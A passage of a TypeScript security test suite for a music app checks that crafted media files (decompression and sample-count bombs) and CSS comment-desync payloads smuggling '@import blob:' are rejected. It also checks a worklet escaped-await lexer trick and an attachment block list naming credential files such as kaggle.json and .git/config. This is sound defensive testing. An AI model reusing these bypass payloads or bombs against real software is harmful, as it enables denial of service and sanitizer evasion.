  const opusHead = cat(enc("OpusHead"), new Uint8Array([1, 2, 0, 0, 0x80, 0xbb, 0, 0, 0, 0, 0]));
  const opusTags = cat(enc("OpusTags"), new Uint8Array(8));
  const oggPages: Uint8Array[] = [
    makeOggPage(0x02, 0, 0, [opusHead.length], opusHead),
    makeOggPage(0x00, 0, 1, [opusTags.length], opusTags),
  ];
  let seq = 2;
  for (let p = 0; p < 10; p++) {
    // Page A: 255-byte packet prefix (continued)
    oggPages.push(makeOggPage(0x00, 0, seq++, [255], new Uint8Array(255).fill(0x1d)));
    // Page B: empty continuation page (segCount === 0)
    oggPages.push(makeOggPage(0x01, 0, seq++, [], new Uint8Array(0)));
    // Page C: tail bytes starting with 0x80 (would falsely look like 2.5ms = 120 samples if misparsed)
    oggPages.push(makeOggPage(0x01, 120 * (p + 1), seq++, [2], new Uint8Array([0x80, 0x00])));
  }
  const oggEst = estimateEncodedAudioSamples(cat(...oggPages), MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000);
  assert.equal(oggEst.ok, true);
  if (oggEst.ok) {
    assert.ok(oggEst.samples >= 10 * 5760 * 2, `Ogg Opus continuation across empty page must bill >= 115200 samples, got ${oggEst.samples}`);
  }

  // 4. AVIF `moov/meta/iinf/infe` item-ID shadowing and duplicate `infe` IDs must fail closed or keep inspecting item 1.
  const av1Tiny64 = new Uint8Array([0x0a, 0x04, 0x18, 0x15, 0x7f, 0xf8]); // 64x64
  // Build a valid 1-byte reduced_still_picture_header AV1 seq header declaring 8192x8192 (13-bit max dims: width_bits=13-1=12, height_bits=13-1=12)
  // seq_profile=0(3b), still_picture=1(1b), reduced_still_picture_header=1(1b), seq_level_idx=0(5b),
  // frame_width_bits_minus_1=12(4b: 1100), frame_height_bits_minus_1=12(4b: 1100),
  // max_frame_width_minus_1=8191(13b: 1111111111111), max_frame_height_minus_1=8191(13b: 1111111111111)
  // Bits: 000 1 1 00000 1100 1100 1111111111111 1111111111111 0000
  // Bytes: 00011000=0x18, 00110011=0x33, 00111111=0x3f, 11111111=0xff, 11111111=0xff, 11110000=0xf0
  const av1Huge8192 = new Uint8Array([0x0a, 0x06, 0x18, 0x33, 0x3f, 0xff, 0xff, 0xf0]);
  const infeAv1_1 = box("infe", cat(new Uint8Array([2, 0, 0, 0, 0, 1, 0, 0]), enc("av01"), new Uint8Array([0])));
  const infeAv1_2 = box("infe", cat(new Uint8Array([2, 0, 0, 0, 0, 2, 0, 0]), enc("av01"), new Uint8Array([0])));
  const infeExif_1 = box("infe", cat(new Uint8Array([2, 0, 0, 0, 0, 1, 0, 0]), enc("Exif"), new Uint8Array([0])));
  const topIinf = box("iinf", cat(new Uint8Array([0, 0, 0, 0, 0, 2]), infeAv1_1, infeAv1_2));
  const topIdat = box("idat", cat(av1Huge8192, av1Tiny64));
  const topIloc = box("iloc", cat(
    new Uint8Array([1, 0, 0, 0, 0x44, 0x00, 0x00, 0x02]),
    new Uint8Array([0, 1, 0, 1, 0, 0, 0, 1]), u32be(0), u32be(av1Huge8192.length),
    new Uint8Array([0, 2, 0, 1, 0, 0, 0, 1]), u32be(av1Huge8192.length), u32be(av1Tiny64.length),
  ));
  const topIspe = box("ispe", cat(new Uint8Array(4), u32be(16), u32be(16)));
  const topMeta = box("meta", cat(new Uint8Array(4), topIinf, box("iprp", box("ipco", topIspe)), topIloc, topIdat));
  const shadowMoov = box("moov", box("meta", cat(new Uint8Array(4), box("iinf", cat(new Uint8Array([0, 0, 0, 0, 0, 1]), infeExif_1)))));
  const shadowedAvif = cat(box("ftyp", enc("avif\0\0\0\0avifmif1")), topMeta, shadowMoov);
  const shadowInsp = inspectEncodedImageDimensions(shadowedAvif);
  assert.equal(shadowInsp.ok, true);
  if (shadowInsp.ok) {
    assert.ok(shadowInsp.width >= 8192 && shadowInsp.height >= 8192, `moov/meta must not shadow top-level av01 item 1: ${JSON.stringify(shadowInsp)}`);
  }
  // Duplicate itemId inside top-level iinf must fail closed.
  const dupIinf = box("iinf", cat(new Uint8Array([0, 0, 0, 0, 0, 2]), infeAv1_1, infeExif_1));
  const dupMeta = box("meta", cat(new Uint8Array(4), dupIinf, box("iprp", box("ipco", topIspe)), topIloc, topIdat));
  const dupAvif = cat(box("ftyp", enc("avif\0\0\0\0avifmif1")), dupMeta);
  assert.equal(inspectEncodedImageDimensions(dupAvif).ok, false, "duplicate infe itemId must fail closed");

  // 5. Transferable Web Streams (ReadableStream/WritableStream/TransformStream) and WebGL2 MSAA round-up + compressedTexImage2D/3D
  //    in an isolated Node child process running installGraphicsAllocationGuards().
  const gScript = `
    import assert from "node:assert/strict";
    import { installGraphicsAllocationGuards } from ${JSON.stringify(pathToFileURL(resolve(process.cwd(), "shared/graphics-budget.ts")).href)};

    let rbW = 0, rbH = 0, rbFmt = 0, rbSamples = 0;
    const fakeRb = {};
    const fakeTex = {};
    class FakeWebGL2 {
      getParameter(p) {
        if (p === 0x8ca7) return fakeRb;
        if (p === 0x8069 || p === 0x806a || p === 0x8c1d) return fakeTex;
        return null;
      }
      getRenderbufferParameter(_t, p) {
        if (p === 0x8d42) return rbW;
        if (p === 0x8d43) return rbH;
        if (p === 0x8d44) return rbFmt;
        if (p === 0x8cab) return rbSamples;
        return 0;
      }
      renderbufferStorageMultisample(_t, samples, fmt, w, h) {
        rbW = w;
        rbH = h;
        rbFmt = fmt;
        // Simulate Chromium/ANGLE rounding requested samples=1 UP to 4x MSAA.
        rbSamples = w > 0 && h > 0 ? (samples > 0 ? Math.max(4, samples) : 0) : 0;
      }
      compressedTexImage2D() {}
      compressedTexImage3D() {}
    }
    globalThis.WebGL2RenderingContext = FakeWebGL2;
    globalThis.postMessage = () => {};
    installGraphicsAllocationGuards({ maxDim: 4096 });

    // (a) Transferable Web Streams must be rejected in structuredClone and window.postMessage.
    const ts = new TransformStream();
    assert.throws(() => structuredClone(ts.readable, { transfer: [ts.readable] }), /cannot transfer graphics surfaces or streams/);
    assert.throws(() => structuredClone(ts.writable, { transfer: [ts.writable] }), /cannot transfer graphics surfaces or streams/);
    assert.throws(() => structuredClone(ts, { transfer: [ts] }), /cannot transfer graphics surfaces or streams/);
    assert.throws(() => globalThis.postMessage(ts.readable, "*", [ts.readable]), /cannot transfer graphics surfaces or streams/);

    // (b) WebGL2 renderbufferStorageMultisample with samples=1 rounded up to 4x MSAA by ANGLE:
    //     4096x4096xRGBA8 (4B) x 4 = 256 MiB > MAX_WEBGL_SINGLE_ALLOC_BYTES (128 MiB) must throw & reset rb to 0x0.
    const gl = new FakeWebGL2();
    assert.throws(
      () => gl.renderbufferStorageMultisample(0x8d41, 1, 0x8058 /* RGBA8 */, 4096, 4096),
      /actual MSAA allocation/,
      "rounded-up 4x MSAA renderbuffer exceeding per-buffer limit must fail closed",
    );
    assert.equal(rbW, 0, "rejected MSAA renderbuffer must be reset to 0x0");
    assert.equal(rbH, 0, "rejected MSAA renderbuffer must be reset to 0x0");

    // (c) compressedTexImage2D / 3D must bill uncompressed RGBA8 footprint (preventing ETC2/ASTC VRAM amplification).
    //     4096x4096x16 slices -> 1 GiB uncompressed > 128 MiB single cap even with tiny compressed payload.
    assert.throws(
      () => gl.compressedTexImage3D(0x806f, 0, 0x9274 /* COMPRESSED_RGB8_ETC2 */, 4096, 4096, 16, 0, new Uint8Array(64)),
      /per-texture limit/,
      "compressedTexImage3D must enforce uncompressed RGBA8 footprint limit",
    );
    console.log("GRAPHICS_PASS38_OK");
  `;
  const gRun = spawnSync(process.execPath, ["--input-type=module", "-e", gScript], { encoding: "utf8", timeout: 15_000 });
  assert.equal(gRun.status, 0, `Pass 38 graphics child test failed:\n${gRun.stderr}`);
  assert.match(gRun.stdout, /GRAPHICS_PASS38_OK/);

  // 6. CLI browser initScript assertSafeCliStyleCss must block newline bad-string and unquoted url(/*) @import blob: bypasses.
  const { initScript } = await import("../browser.ts");
  const vm = await import("node:vm");
  let textContentStore = "";
  class FakeNode {
    get nodeType() { return 1; }
    get firstChild() { return null; }
    get nextSibling() { return null; }
    get parentNode() { return null; }
    get parentElement() { return null; }
    get textContent() { return textContentStore; }
    set textContent(v: unknown) { textContentStore = String(v); }
    get nodeValue() { return null; }
    set nodeValue(_: unknown) {}
  }
  class FakeElement extends FakeNode {
    get localName() { return "style"; }
  }
  class FakeHTMLStyleElement extends FakeElement {}
  class FakeCharData extends FakeNode {
    get nodeType() { return 3; }
  }
  const cssCtx: Record<string, unknown> = {
    Node: FakeNode,
    Element: FakeElement,
    HTMLStyleElement: FakeHTMLStyleElement,
    CharacterData: FakeCharData,
    Document: class {},
    DocumentFragment: class {},
    ShadowRoot: class {},
    Range: class {},
    Selection: class {},
    HTMLIFrameElement: class {},
    document: { createElement: () => new FakeHTMLStyleElement() },
    console,
  };
  cssCtx.window = cssCtx;
  cssCtx.globalThis = cssCtx;
  vm.runInNewContext(initScript(1), cssCtx);
  const styleEl = new FakeHTMLStyleElement();
  assert.throws(
    () => { styleEl.textContent = '@import url(/*);\n@import "blob:https://example.com/1";'; },
    /@import with blob:/,
    "unquoted url(/*) must not hide subsequent @import blob:",
  );
  assert.throws(
    () => { styleEl.textContent = '@import "a\n"/*";\n@import "blob:https://example.com/2";'; },
    /@import with blob:/,
    "newline-terminated bad-string before /* must not hide subsequent @import blob:",
  );
  assert.doesNotThrow(
    () => { styleEl.textContent = "body { color: red; }"; },
    "benign CSS remains allowed",
  );

  // 7. CLI Float32 arithmetic clamping (`applyFx`, `mixcheck` `stemsMatch`/`kickToMixDb`) & `master()` floored metrics.
  const { applyFx } = await import("../mixchain.ts");
  const { mixcheck } = await import("../mixcheck.ts");
  const { master } = await import("../master.ts");
  const sr = 48_000;
  const fxChs = [new Float32Array(sr).fill(3e38), new Float32Array(sr).fill(-3e38)];
  applyFx(fxChs, sr, { gain: 12, width: 2 });
  assert.equal(Number.isFinite(fxChs[0][0]), true, "applyFx gain+width must clamp finite float32 without ±Infinity");
  assert.equal(Number.isFinite(fxChs[1][0]), true, "applyFx gain+width must clamp finite float32 without ±Infinity");

  const stemA = new Float32Array(sr).fill(3e38);
  const stemB = new Float32Array(sr).fill(3e38);
  const mixBuf = new Float32Array(sr).fill(3e38);
  const mcReport = mixcheck(
    { name: "mix.wav", path: "mix.wav", channels: [mixBuf, mixBuf], sampleRate: sr },
    {
      stems: [
        { name: "a.wav", path: "a.wav", channels: [stemA, stemA], sampleRate: sr },
        { name: "b.wav", path: "b.wav", channels: [stemB, stemB], sampleRate: sr },
      ],
    },
  );
  assert.equal(Number.isFinite(mcReport.stemsMatch?.correlation), true, "stemsMatch.correlation must stay finite on 3e38 stems");
  assert.equal(Number.isFinite(mcReport.stemsMatch?.levelDb), true, "stemsMatch.levelDb must stay finite on 3e38 stems");

  // Quiet 20 Hz sub-bass clip attenuated below -70 LUFS by master() HPF must floor outputLufs at -180 and report null contrast.
  const sub20 = new Float32Array(sr * 2);
  for (let i = 0; i < sub20.length; i++) sub20[i] = 0.002 * Math.sin((2 * Math.PI * 20 * i) / sr);
  const mLow = master([Float32Array.from(sub20), Float32Array.from(sub20)], sr, { target: "phone" });
  assert.equal(Number.isFinite(mLow.outputLufs), true, `master outputLufs must be finite, got ${mLow.outputLufs}`);
  assert.ok(mLow.outputLufs >= -180, `master outputLufs must be floored at -180, got ${mLow.outputLufs}`);
  assert.equal(mLow.dynamics.contrastBefore, null, "short clip contrastBefore must be null rather than NaN");
  assert.equal(mLow.dynamics.contrastAfter, null, "short clip contrastAfter must be null rather than NaN");
});

test("Pass 39: worklet escaped-await lexer, raw-FLAC/ADTS & MP4 zero-delta elst audio parsers, Array-expando clone & #url/@url CSS guards, Ditto/attachment isolation, and CLI tempo/DSP clamping", async () => {
  // 1. Worklet module analyzer catches Unicode-escaped `await` in `for await` and `for (await using ... of)`.
  const analyzeWorklet = createWorkletModuleAnalyzer();
  for (const snippet of [
    'for (\\u0061wait using of of /`/g) {}\nimport "https://example.invalid/x.js"; // `)',
    'for \\u0061wait (const x of []) /`/g\nimport "https://example.invalid/x.js"; // `',
    'for \\u0061wait (const x of /`/g) {}\nimport "https://example.invalid/x.js"; // `)',
  ]) {
    const res = analyzeWorklet(snippet);
    assert.ok(
      res.specifiers.some((s) => s.value === "https://example.invalid/x.js"),
      `worklet analyzer must detect static import after escaped await in: ${snippet}`,
    );
  }

  // 2. Pre-decode audio budget: headerless raw FLAC matching ADTS syncword (`0xFF 0xF8`) must be billed
  //    against CRC-8-validated FLAC frames rather than a single ADTS frame.
  const flacCrc8 = (buf: Uint8Array, start: number, end: number): number => {
    let crc = 0;
    for (let i = start; i < end; i++) {
      crc ^= buf[i];
      for (let b = 0; b < 8; b++) crc = (crc & 0x80) !== 0 ? ((crc << 1) ^ 0x07) & 0xff : (crc << 1) & 0xff;
    }
    return crc;
  };
  const makeRawFlacFrameHdr = (frameIndex: number): Uint8Array => {
    // 0xFF 0xF8 (fixed blocksize FLAC syncword, also matches ADTS 0xFF 0xF0 mask),
    // bsCode=0xE (16384 samples), srCode=0x4 (8 kHz -> 6x resample to 48 kHz),
    // chCode=0x7 (8 channels), ssCode=0x4 (16-bit), reserved=0 -> 0x78.
    const hdr = new Uint8Array(6);
    hdr[0] = 0xff;
    hdr[1] = 0xf8;
    hdr[2] = 0xe4;
    hdr[3] = 0x78;
    hdr[4] = frameIndex & 0x7f;
    hdr[5] = flacCrc8(hdr, 0, 5);
    return hdr;
  };
  // Craft first 7 bytes so ADTS frameSize === total length (1800 bytes), filled with 60 valid 8kHz/8ch/16384-sample FLAC frame headers:
  // 60 * 16384 * 8 * (48000 / 8000) = 47,185,920 samples > 32,000,000 budget!
  const rawFlacPolyglot = new Uint8Array(1800);
  const adtsFrameSize = rawFlacPolyglot.length; // 1800 = 0b0_0111_0000_1000
  rawFlacPolyglot[0] = 0xff;
  rawFlacPolyglot[1] = 0xf8; // protection_absent=0 -> headerSize=9, MPEG-4 ID=1, layer=00
  rawFlacPolyglot[2] = 0xe4; // srIdx = (0xe4 >> 2) & 0x0f = 9 (12 kHz), chCfg hi bit = 0
  rawFlacPolyglot[3] = 0x40 | ((adtsFrameSize >> 11) & 0x03); // chCfg=1 (mono), frameSize top 2 bits
  rawFlacPolyglot[4] = (adtsFrameSize >> 3) & 0xff;
  rawFlacPolyglot[5] = (adtsFrameSize & 0x07) << 5;
  rawFlacPolyglot[6] = 0x00;
  for (let fi = 0; fi < 60; fi++) {
    rawFlacPolyglot.set(makeRawFlacFrameHdr(fi), 16 + fi * 24);
  }
  const flacPolyRes = estimateEncodedAudioSamples(rawFlacPolyglot, 32_000_000, 48000);
  assert.equal(flacPolyRes.ok, false, "headerless raw FLAC matching ADTS syncword must be rejected");

  // 3. Pre-decode MP4 `elst` replay with zero-delta `stts` (`sample_delta = 0`) must bill `packetCount * elstNonEmptyEntries`.
  const box = (type: string, body: Uint8Array): Uint8Array => {
    const out = new Uint8Array(8 + body.length);
    const dv = new DataView(out.buffer);
    dv.setUint32(0, out.length, false);
    for (let i = 0; i < 4; i++) out[4 + i] = type.charCodeAt(i);
    out.set(body, 8);
    return out;
  };
  const concatU8 = (...parts: Uint8Array[]): Uint8Array => {
    const total = parts.reduce((s, p) => s + p.length, 0);
    const out = new Uint8Array(total);
    let off = 0;
    for (const p of parts) { out.set(p, off); off += p.length; }
    return out;
  };
  const ftyp = box("ftyp", new Uint8Array([0x69, 0x73, 0x6f, 0x6d, 0, 0, 0, 0, 0x69, 0x73, 0x6f, 0x6d]));
  const mvhdBody = new Uint8Array(100);
  new DataView(mvhdBody.buffer).setUint32(12, 1000, false); // timescale = 1000
  new DataView(mvhdBody.buffer).setUint32(16, 50, false); // duration = 50 ticks
  const mdhdBody = new Uint8Array(24);
  new DataView(mdhdBody.buffer).setUint32(12, 48000, false);
  new DataView(mdhdBody.buffer).setUint32(16, 48000, false);
  const hdlrBody = new Uint8Array(25);
  hdlrBody.set([0x73, 0x6f, 0x75, 0x6e], 8); // "soun"
  // Minimal mp4a sample entry with 2ch @ 48 kHz and AAC-LC esds (AOT=2, srIdx=3 (48kHz), ch=2).
  const esdsPayload = new Uint8Array([
    0, 0, 0, 0,
    0x03, 0x19, 0x00, 0x01, 0x00,
    0x04, 0x11, 0x40, 0x15, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0,
    0x05, 0x02, 0x11, 0x90,
  ]);
  const mp4aBody = new Uint8Array(28 + 8 + esdsPayload.length);
  const mp4aDv = new DataView(mp4aBody.buffer);
  mp4aDv.setUint16(16, 2, false); // channels = 2
  mp4aDv.setUint32(24, 48000 << 16, false); // sampleRate = 48000.0
  mp4aBody.set(box("esds", esdsPayload), 28);
  const mp4aBox = box("mp4a", mp4aBody);
  const stsdBody = concatU8(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), mp4aBox);
  const sttsBody = new Uint8Array(16);
  const sttsDv = new DataView(sttsBody.buffer);
  sttsDv.setUint32(4, 1, false);
  sttsDv.setUint32(8, 470, false); // 470 packets
  sttsDv.setUint32(12, 0, false); // sample_delta = 0 (all packets pts = 0)
  const stszBody = new Uint8Array(12);
  new DataView(stszBody.buffer).setUint32(4, 10, false); // sample_size = 10
  new DataView(stszBody.buffer).setUint32(8, 470, false); // sample_count = 470
  const elstEntries = 50;
  const elstBody = new Uint8Array(8 + elstEntries * 12);
  const elstDv = new DataView(elstBody.buffer);
  elstDv.setUint32(4, elstEntries, false);
  for (let i = 0; i < elstEntries; i++) {
    elstDv.setUint32(8 + i * 12, 1, false); // segment_duration = 1
    elstDv.setInt32(8 + i * 12 + 4, 0, false); // media_time = 0 (non-empty)
    elstDv.setUint32(8 + i * 12 + 8, 0x00010000, false); // media_rate = 1.0
  }
  const stbl = box("stbl", concatU8(box("stsd", stsdBody), box("stts", sttsBody), box("stsz", stszBody)));
  const minf = box("minf", stbl);
  const mdia = box("mdia", concatU8(box("mdhd", mdhdBody), box("hdlr", hdlrBody), minf));
  const edts = box("edts", box("elst", elstBody));
  const trak = box("trak", concatU8(edts, mdia));
  const moov = box("moov", concatU8(box("mvhd", mvhdBody), trak));
  const mp4ZeroDelta = concatU8(ftyp, moov);
  const mp4Res = estimateEncodedAudioSamples(mp4ZeroDelta, 32_000_000, 48000);
  assert.equal(mp4Res.ok, false, "MP4 zero-delta stts + 50 elst replay (470*50*1024*2 = 48.1M) must exceed 32M cap");

  // 4. Graphics budget: structuredClone Array expando bypass & sparse array CPU hang, plus #url(/*)/@url(/*) CSS desync.
  const gScript = `
    import assert from "node:assert/strict";
    import { installGraphicsAllocationGuards } from ${JSON.stringify(pathToFileURL(resolve(process.cwd(), "shared/graphics-budget.ts")).href)};

    class FakeImageData {
      constructor(w, h) { this._w = w; this._h = h; this.data = new Uint8ClampedArray(w * h * 4); }
      get width() { if (!(this instanceof FakeImageData)) throw new TypeError("Illegal invocation"); return this._w; }
      get height() { if (!(this instanceof FakeImageData)) throw new TypeError("Illegal invocation"); return this._h; }
    }
    const origStructuredClone = globalThis.structuredClone;
    globalThis.ImageData = FakeImageData;
    globalThis.structuredClone = (val, opts) => {
      if (Array.isArray(val) && val.secret instanceof FakeImageData) {
        const out = [];
        out.secret = new FakeImageData(val.secret.width, val.secret.height);
        return out;
      }
      return origStructuredClone(val, opts);
    };
    installGraphicsAllocationGuards({ maxDim: 4096 });

    const img = new ImageData(16, 16);
    const arr = [];
    arr.secret = img;
    assert.throws(
      () => structuredClone(arr),
      /cannot clone or transfer graphics surfaces/,
      "structuredClone must inspect Array expando properties",
    );

    const sparse = [];
    sparse[0x7fffffff] = 1;
    const t0 = performance.now();
    const clonedSparse = structuredClone(sparse);
    const elapsed = performance.now() - t0;
    assert.equal(clonedSparse[0x7fffffff], 1);
    assert.ok(elapsed < 500, "sparse array clone inspection must not hang (" + elapsed + "ms)");

    // Large flat arrays of primitives (> MAX_CLONE_SCAN_NODES) must remain cloneable.
    const flat = new Array(150_000).fill(1);
    const clonedFlat = structuredClone(flat);
    assert.equal(clonedFlat.length, 150_000);
    console.log("GRAPHICS_PASS39_OK");
  `;
  const gRun = spawnSync(process.execPath, ["--input-type=module", "-e", gScript], { encoding: "utf8", timeout: 10_000 });
  assert.equal(gRun.status, 0, `Pass 39 graphics child test failed:\n${gRun.stderr}`);
  assert.match(gRun.stdout, /GRAPHICS_PASS39_OK/);

  // CSS comment-stripper desync via #url(/*) and @url(/*) must not bypass @import "blob:..." checks.
  for (const cssPayload of [
    '@import "x" supports((--a: #url(/*)"*/ "/*")));\n@import "blob:http://127.0.0.1/sheet";',
    '@import "x" supports((--a: @url(/*)"*/ "/*")));\n@import "blob:http://127.0.0.1/sheet";',
  ]) {
    assert.throws(
      () => assertSafeCssDataImages(cssPayload, "style"),
      /@import with blob: URLs/,
      `assertSafeCssDataImages must reject #url/@url desync: ${cssPayload}`,
    );
  }
  // Verify cli/browser.ts initScript() style guard also rejects #url(/*) and @url(/*) desyncs.
  const styleRealm = vm.createContext({
    Math,
    Number,
    String,
    Object,
    Array,
    Reflect,
    Set,
    Error,
    TypeError,
    RangeError,
    document: { createElement: () => ({}), head: {}, documentElement: {} },
    Node: { prototype: {} },
    Element: { prototype: {} },
    HTMLStyleElement: { prototype: {} },
    CharacterData: { prototype: {} },
    navigator: {},
    window: {},
  });
  styleRealm.window = styleRealm;
  // Extract assertSafeCliStyleCss directly from initScript(0) source and test it in isolation.
  const cliInitSrc = initScript(0);
  const fnStart = cliInitSrc.indexOf("const assertSafeCliStyleCss = (cssText) => {");
  const fnEnd = cliInitSrc.indexOf("const getParentElementSafe = (node) => {", fnStart);
  assert.ok(fnStart > 0 && fnEnd > fnStart, "initScript must contain assertSafeCliStyleCss");
  const cliCssCheck = vm.runInContext(
    `(() => {
      const _String = String;
      const _reflectApply = Reflect.apply;
      const _indexOf = String.prototype.indexOf;
      const _toLower = String.prototype.toLowerCase;
      const _charCodeAt = String.prototype.charCodeAt;
      const _slice = String.prototype.slice;
      ${cliInitSrc.slice(fnStart, fnEnd)}
      return assertSafeCliStyleCss;
    })()`,
    styleRealm,
  ) as (css: string) => void;
  for (const cssPayload of [
    '@import "x" supports((--a: #url(/*)"*/ "/*")));\n@import "blob:http://127.0.0.1/sheet";',
    '@import "x" supports((--a: @url(/*)"*/ "/*")));\n@import "blob:http://127.0.0.1/sheet";',
  ]) {
    assert.throws(
      () => cliCssCheck(cssPayload),
      /@import with blob: URLs/,
      `cli/browser.ts assertSafeCliStyleCss must reject #url/@url desync`,
    );
  }

  // 5. Electron Ditto accountKey origin binding, custom.key origin reset, cliMode host-resolver-rules,
  //    and expanded bridge attachment denylist.
  const dittoSrc = readFileSync(resolve(process.cwd(), "electron/ditto.ts"), "utf8");
  const sharedHttpSrc = readFileSync(resolve(process.cwd(), "shared/http.ts"), "utf8");
  assert.match(dittoSrc, /const SECRET_ACCOUNT_API_ORIGIN = "ditto\.accountApiOrigin"/);
  assert.match(sharedHttpSrc, /export const DEFAULT_DITTO_API_ORIGIN = "https:\/\/api\.heyditto\.ai"/);
  assert.match(dittoSrc, /setSecret\(SECRET_ACCOUNT_API_ORIGIN, dittoApiBase\(\)\)/);
  assert.match(dittoSrc, /deleteSecret\(SECRET_ACCOUNT_API_ORIGIN\)/);
  assert.match(dittoSrc, /assertMatchingDittoOrigins\(issuingApiBase, targetRouterBase\)/);

  const mainSrc = readFileSync(resolve(process.cwd(), "electron/main.ts"), "utf8");
  assert.match(mainSrc, /appendSwitch\("host-resolver-rules", "MAP \* ~NOTFOUND, EXCLUDE 127\.0\.0\.1"\)/);
  assert.match(mainSrc, /if \(prevNormalized !== validatedUrl\) \{\s*deleteSecret\("custom\.key"\);/);

  const home = "/Users/testuser";
  const attachOpts = {
    home,
    dittoHomeDirs: ["/opt/custom-ditto"],
    resolveReal: (p: string) => p,
    isRegularFile: () => true,
  };
  for (const blocked of [
    `${home}/.kaggle/kaggle.json`,
    `${home}/.sfdx/alias.json`,
    `${home}/Library/Application Support/Claude/claude_desktop_config.json`,
    `${home}/Library/Application Support/Cursor/User/globalStorage/state.vscdb.json`,
    `${home}/Projects/song/.git/config`,
    "/opt/custom-ditto/userdata/secrets/token.json",
  ]) {
    assert.equal(resolveAllowedBridgeAttachmentPath(blocked, attachOpts).ok, false, `must block ${blocked}`);
  }
  assert.equal(
    resolveAllowedBridgeAttachmentPath(`${home}/Music/chord.txt`, attachOpts).ok,
    true,
    "ordinary user audio/text file must remain allowed",
  );

  // 6. CLI tempo/key/DSP float32 clamping & NaN resilience.
  const [{ estimateTempo, estimateKey }, { analyzePcm }, { samplePeak, rmsDb }, { loudnessStats }] = await Promise.all([
    import("../music-features.ts"),
    import("../analyze.ts"),
    import("../dsp.ts"),
    import("../spectrum.ts"),
  ]);
  const extremeL = new Float32Array(48000 * 5).fill(3e38);
  const extremeR = new Float32Array(48000 * 5).fill(3e38);
  const tempoRes = estimateTempo([extremeL, extremeR], 48000);
  assert.equal(tempoRes.bpm, null, "constant 3e38 stereo float32 must not fabricate a tempo via NaN bypass");
  assert.equal(tempoRes.confidence, 0);
  const keyRes = estimateKey([extremeL, extremeR], 48000);
  assert.equal(Number.isFinite(keyRes.confidence), true);
  assert.ok(samplePeak([extremeL, extremeR]) <= 1e12, "samplePeak must clamp extreme finite float32 samples");
  assert.ok(rmsDb([extremeL, extremeR]) <= 250, "rmsDb must clamp extreme finite float32 samples");
  const stats = loudnessStats([extremeL.subarray(0, 48000), extremeR.subarray(0, 48000)], 48000);
  assert.ok(stats.samplePeakDb <= 250, `loudnessStats samplePeakDb must stay clamped, got ${stats.samplePeakDb}`);
  const nanBuf = new Float32Array(48000);
  nanBuf[10] = 0.5;
  nanBuf[20] = Number.NaN;
  const rep = analyzePcm([nanBuf], 48000);
  assert.equal(Number.isFinite(rep.energy[0].peakDb), true, "analyzePcm energy peakDb must ignore NaN samples");
});

test("Pass 40: QuickTime stsd v1/v2 PCM packet expansion, CSS CDO <!--url(/*) desync, StylePropertyMap TOCTOU, CSS.paintWorklet lockdown, HTTP/Ditto origin binding, and CLI mono/rmsEnvelope/mixcheck bounds", async () => {
  const { estimateEncodedAudioSamples } = await import("../../shared/audio-budget.ts");
  const { assertSafeCssDataImages } = await import("../../shared/graphics-budget.ts");
  const { validateServiceBaseUrl } = await import("../../shared/http.ts");
  const { createWorkletModuleAnalyzer, installWorkletAddModuleGuard } = await import("../../shared/worklet-guard.ts");

  const box = (type: string, body: Uint8Array): Uint8Array => {
    const out = new Uint8Array(8 + body.length);
    const dv = new DataView(out.buffer);
    dv.setUint32(0, out.length, false);
    for (let i = 0; i < 4; i++) out[4 + i] = type.charCodeAt(i);
    out.set(body, 8);
    return out;
  };
  const concat = (...parts: Uint8Array[]): Uint8Array => {
    const total = parts.reduce((acc, p) => acc + p.length, 0);
    const out = new Uint8Array(total);
    let off = 0;
    for (const p of parts) {
      out.set(p, off);
      off += p.length;
    }
    return out;
  };
  const buildQtPcmMov = (version: 1 | 2): Uint8Array => {
    const ftyp = box("ftyp", new TextEncoder().encode("qt  \0\0\0\0qt  "));
    const mvhd = new Uint8Array(100);
    new DataView(mvhd.buffer).setUint32(12, 1000, false);
    new DataView(mvhd.buffer).setUint32(16, 100, false);
    const mdhd = new Uint8Array(24);
    new DataView(mdhd.buffer).setUint32(12, 8000, false);
    new DataView(mdhd.buffer).setUint32(16, 200, false);
    const hdlr = new Uint8Array(24);
    hdlr.set(new TextEncoder().encode("soun"), 8);
    let entry: Uint8Array;
    if (version === 1) {
      entry = new Uint8Array(52);
      const dv = new DataView(entry.buffer);
      dv.setUint32(0, 52, false);
      entry.set(new TextEncoder().encode("raw "), 4);
      dv.setUint16(16, 1, false); // qtVer = 1
      dv.setUint16(24, 2, false); // channels = 2
      dv.setUint16(32, 8000, false); // sr = 8000
      dv.setUint32(36, 2, false); // samplesPerPacket = 2
      dv.setUint32(40, 32768, false); // bytesPerPacket
      dv.setUint32(44, 65536, false); // bytesPerFrame = 65536
    } else {
      entry = new Uint8Array(72);
      const dv = new DataView(entry.buffer);
      dv.setUint32(0, 72, false);
      entry.set(new TextEncoder().encode("lpcm"), 4);
      dv.setUint16(16, 2, false); // qtVer = 2
      dv.setUint32(36, 72, false); // sizeOfStructOnly
      dv.setFloat64(40, 8000, false); // sr = 8000
      dv.setUint32(48, 2, false); // channels = 2
      dv.setUint32(56, 8, false); // bitsPerChannel = 8
      dv.setUint32(64, 65536, false); // constBytesPerAudioPacket = 65536
      dv.setUint32(68, 2, false); // constLPCMFramesPerAudioPacket = 2 (>1 bypass attempt)
    }
    const stsdHeader = new Uint8Array(8);
    new DataView(stsdHeader.buffer).setUint32(4, 1, false);
    const stsd = box("stsd", concat(stsdHeader, entry));
    const stts = new Uint8Array(16);
    new DataView(stts.buffer).setUint32(4, 1, false);
    new DataView(stts.buffer).setUint32(8, 200, false);
    new DataView(stts.buffer).setUint32(12, 1, false);
    const stsz = new Uint8Array(12);
    new DataView(stsz.buffer).setUint32(4, 1, false); // fixedSize = 1
    new DataView(stsz.buffer).setUint32(8, 200, false); // count = 200
    const stbl = box("stbl", concat(stsd, box("stts", stts), box("stsz", stsz)));
    const minf = box("minf", stbl);
    const mdia = box("mdia", concat(box("mdhd", mdhd), box("hdlr", hdlr), minf));
    const trak = box("trak", mdia);
    const moov = box("moov", concat(box("mvhd", mvhd), trak));
    return concat(ftyp, moov);
  };

  // 1. QuickTime stsd v1 (bytesPerFrame) & v2 (constBytesPerAudioPacket with framesPerPacket > 1)
  //    must reject packet-expanded PCM bombs before decodeAudioData().
  const qtV1Est = estimateEncodedAudioSamples(buildQtPcmMov(1), 32_000_000, 48000);
  assert.equal(qtV1Est.ok, false, "QuickTime stsd v1 bytesPerFrame expansion must exceed 32M budget");
  const qtV2Est = estimateEncodedAudioSamples(buildQtPcmMov(2), 32_000_000, 48000);
